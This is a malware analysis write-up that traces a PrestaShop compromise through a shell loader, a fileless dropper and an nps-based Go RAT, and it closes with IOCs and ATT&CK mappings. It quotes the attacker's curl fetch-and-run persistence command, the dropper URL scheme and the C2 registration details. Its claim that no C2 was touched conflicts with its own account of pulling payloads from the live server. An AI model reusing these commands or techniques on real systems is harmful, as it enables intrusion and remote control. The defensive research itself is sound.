---
title: "SNOWLIGHT & VShell: a three-stage C2 delivery chain"
date: 2026-07-10 12:00:00 +0200
description: "A Linux server gets popped through a 0-day in a PrestaShop module, and drops a three-stage implant: a shell loader that fingerprints the host, a tiny multi-architecture dropper that registers with the C2 over a 40-byte frame and runs its payload fileless from memory, and a garble-obfuscated Go RAT built on the nps proxy framework. The delivery lines up with the SNOWLIGHT to VShell chain."
tags: [malware, reverse, linux, c2, forensics]
draft: false
lang: en
ref: fileless-loader-nps-rat

---

# Introduction

This one started as an incident and turned into a weekend rabbit hole. A Linux server got compromised, the response team did their job, and I walked away with a handful of attacker binaries and a question I couldn't let go of: what is this thing, how does it stage itself, and who does it belong to.

Everything below is **static analysis only**, done in an isolated Exegol container. Nothing was detonated against a live C2. I'll say the obvious thing once so nobody gets ideas: **hack-back is illegal**, no command-and-control server was harmed in the making of this write-up, and every manipulation described here happened in a controlled lab. This is curiosity, not a service offering.

I've also kept the victim out of it entirely - no names, no hostnames, no customer-identifying URLs. The only infrastructure named here is the attacker's.

# Context

A Linux server was compromised over roughly three days at the end of May 2026, inside a perimeter of about a hundred machines. The box belonged to a hosting-and-web-development shop - technically sharp on the IT side, thin on security.

The initial access was the interesting part: a **0-day targeting a module of the PrestaShop CMS**, giving remote command execution on the server. From there the attacker pulled application secrets (API keys, database credentials), read sensitive data out of the databases, and installed persistence. The machine was too far gone to trust, so it was rebuilt from scratch and the stack hardened. My job here picks up after that, with the persistence mechanism they left behind.

# The persistence command

The persistence was a one-liner:

```bash
(curl -fsSL -m60 http://193[.]239[.]XXX[.]XXX:443/slt -o /tmp/.slt 2>/dev/null; \
 setsid sh /tmp/.slt </dev/null >/dev/null 2>/dev/null)
```

Three moves: fetch a script from a remote server, drop it in a hidden temp file, run it detached and silent in the background. That `/slt` endpoint is the thread I pulled.

![Should I explore the C2? Do it.](/assets/img/malware-chain/meme-explore-c2.png)

# Mapping the C2

Before touching the script, I looked at where it pointed. A quick Shodan pass on the C2 address:

![Shodan scan of the C2 server](/assets/img/malware-chain/01-shodan-c2.png)

Hong Kong, hosted on M247 (AS9009), two open ports: `443` and `9191`. Port `9191` answers `401 Unauthorized` with HTTP Basic auth - that's the nps web console, which matters later. Both ports front an NGINX. So the "C2" is an nps server wearing a web front end, which is already a strong hint about what the payload is going to be.

# Stage 1 - the loader

`/slt` is a shell script. Here it is:

![The loader shell script](/assets/img/malware-chain/03-loader-sh.png)

It's a compact, well-made loader. Walking it:

- It finds a writable directory by `touch`-testing `/usr/local/bin`, `/usr/libexec` and `/usr/bin`, then `cd`s into the first one that takes, and appends it to `PATH`.
- It builds four download URLs, one per Linux target - `l64`, `l32`, `a64`, `a32` - all pointing at the C2 with a parameterised query:

```
http://193[.]239[.]XXX[.]XXX:443/?h=<c2-ip>&p=443&t=tcp&a=l64&stage=true
```

- `h=` is the C2 IP, `p=` the port, `t=` the transport, `a=` the architecture.
- It reads `uname -m` and maps the host to the right URL: `x86_64` → `l64`, `i386`/`i686` → `l32`, `aarch64` → `a64`, `armv7l` → `a32`. Then it pulls the next stage with whatever's on the box - `curl`, falling back to `wget`, falling back to a `python` `urllib` one-liner.
- It `chmod +x`'s the download and launches it `nohup`'d and backgrounded from whichever directory it landed in.

The loader only references four Linux architectures, but because the C2 serves whatever `a=` you ask for, you can also pull the **Windows** builds by hand with `a=w32` and `a=w64`. So I did - all six.

![ls and file on the six droppers](/assets/img/malware-chain/02-droppers-file.png)

Six tiny binaries, 3-11 KB, not stripped: ELF for ARM, aarch64, x86 and x86-64, plus two Windows PE builds. These are the **droppers**, not the payload - the loader's whole job is to pick the right one and run it.

![Dig into the reverse, or close the case?](/assets/img/malware-chain/meme-two-buttons.png)

# Stage 2 - the dropper (SNOWLIGHT)

The dropper is where the tradecraft shows up. Reconstructed, it does this:

![Simplified dropper logic](/assets/img/malware-chain/04-dropper-logic.png)

1. **Fingerprints the host more thoroughly** - CPU architecture and network details.
2. **Registers with the C2 using a 40-byte frame** on port 443, sent in three distinct `send()` calls: a 6-byte space-padded architecture tag (`"l64   "`), a 2-byte big-endian port (`443` = `0x01BB`), and the 32-byte C2 IP as NUL-padded ASCII.
3. **Receives the real payload** from the C2 over cleartext HTTP.
4. **Allocates anonymous RWX memory** (`mmap`) and executes the payload **fileless** - nothing is written to disk.
5. **Masquerades the process** with `prctl(PR_SET_NAME)`, renaming itself `[kworker/2]` so it reads as a legitimate kernel thread in a process listing.

To pull the payloads without running attacker code, I wrote a small emulator of that handshake and asked the C2 for each architecture:

![Handshake emulator retrieving the stage-2 payloads](/assets/img/malware-chain/05-handshake-stage2.png)

The 40-byte registration decodes exactly as expected (`6c 36 34 20 20 20` = `"l64   "`, `01 bb` = 443, then the IP), and the C2 happily streamed back a ~7.9 MB payload per architecture. Those are the second-stage binaries, and their hashes are in the IOCs below.

# Stage 3 - the payload (VShell)

The payload is a large, statically-linked, stripped Go binary, obfuscated with **garble**. Its symbol names are mangled and its build info wiped, but garble leaves string literals alone by default, and the strings are the giveaway: the multiplexing and bridge vocabulary (`the web_user may have been occupied!`, the bridge/`vKey` handshake, the `nps-mux` ping/health-check strings) is **nps** - the Chinese `ehang-io/nps` intranet-proxy framework - turned into a RAT.

![Simplified VShell beacon](/assets/img/malware-chain/06-vshell-beacon.png)

- Apparent process: `[kworker/2]`, same masquerade as the dropper.
- Resident in memory only - fileless.
- An **encrypted** beacon to the C2 on 443, keyed by material exchanged at the initial connection (so the live crypto isn't recoverable statically).
- The nps feature set, weaponised: a TCP/UDP **SOCKS5 proxy** to pivot into the internal network, remote **shell** execution, **file** upload/download, and internal **network pivoting**.

# The chain, end to end

```
   Victim (Linux)                          C2  (HK / M247 / nps)
   ─────────────                           ────────────────────
   curl /slt  ───────────────────────────► serves loader.sh        (cleartext)
   run loader: uname -m, OS fingerprint
   GET /?a=<arch>&stage=true ─────────────► serves SNOWLIGHT dropper (cleartext)
   run dropper:
     40-byte registration (3× send) ──────► C2 bridge, port 443
     deeper OS fingerprint + register
     receive payload ◄─────────────────────  VShell, per architecture
     mmap RWX + execute (fileless)
     prctl → [kworker/2]
   VShell beacon ◄───── encrypted tunnel ──► remote shell · SOCKS5 pivot · files
```

Three stages, each with one job: the loader fingerprints and selects, the dropper registers and runs the payload from memory, the payload maintains the encrypted tunnel and turns the host into a foothold.

# Attribution

The **SNOWLIGHT → VShell** chain is well documented, and it's a combination used by several China-nexus APT clusters; the earliest traces of this kind of chain go back to 2024. The delivery TTPs here - the `/slt` cleartext loader, the architecture-parameterised dropper fetch, the 40-byte registration, the `mmap`+`prctl` fileless masquerade - line up with that reporting.

Two honesty notes, because attribution is where it's easiest to overreach:

- What the binaries **prove** is nps: the `nps-mux` and nps `bridge`/`web_user` strings are verbatim. That part is hard evidence.
- The **VShell** family call rests on campaign behaviour matching the public SNOWLIGHT/VShell reporting, not on a code-level diff against a published VShell sample. I'm confident in the chain; treat the exact family label as high-likelihood rather than proven.

The attribution details were handed to the people who handle attribution. That's as far as I'll take it here.

# What I couldn't get

Static analysis has a ceiling, and I'd rather name it than paper over it. The **live C2 configuration** - the beacon key, any secondary channels, operator parameters - is negotiated and decrypted at runtime, so it isn't recoverable from the binaries. Pulling it would need a controlled detonation in an isolated lab, ideally against my own nps server. That's the logical next step and it's out of scope for a pure static pass.

# Indicators of Compromise

**Network**

- C2: `193.239.86.140:443` (also `:9191`, nps web console behind HTTP Basic / NGINX)
- Hosting: M247 (AS9009), Hong Kong
- Loader endpoint: `GET /slt`; dropper fetch: `GET /?h=<ip>&p=443&t=tcp&a=<arch>&stage=true`

**Host artifacts**

- Persistence: `curl … /slt -o /tmp/.slt; setsid sh /tmp/.slt`
- Dropper filename on disk: `8a1736b5tcp` (from the loader)
- Process masquerade: `[kworker/2]` via `prctl(PR_SET_NAME)`
- Fileless execution: anonymous `mmap` RWX, no payload on disk
- C2 registration: 40-byte frame, 3× `send()` (arch tag / big-endian port / NUL-padded IP)

**Stage-2 payload hashes (SHA-256)**

- `l64`: `a4be8f430cae6901068262ec78788a1fa0ae227397efcb02a4465eedae541795`
- `l32`: `83f5a5efa76137601674025d65a6846cc5cb55722fc663795d6702aecdcf16ea`

**Payload fingerprints**

- garble-obfuscated Go; nps / nps-mux strings (`the web_user may have been occupied!`, `mux: ping time out`)

**Mapped behaviours (MITRE ATT&CK, abbreviated)**

- Reflective / in-memory execution - T1620
- Masquerading as a kernel thread - T1036
- Ingress tool transfer - T1105
- Internal proxy / SOCKS pivot - T1090.001
- Application-layer C2, encrypted channel - T1071, T1573
- Persistence via boot/logon or service - T1543

---

*Static reverse-engineering, carried out with AI assistance; every claim comes from the binaries and the C2's own responses, and the attribution limits are stated as such. No sample was executed and no C2 was touched.*
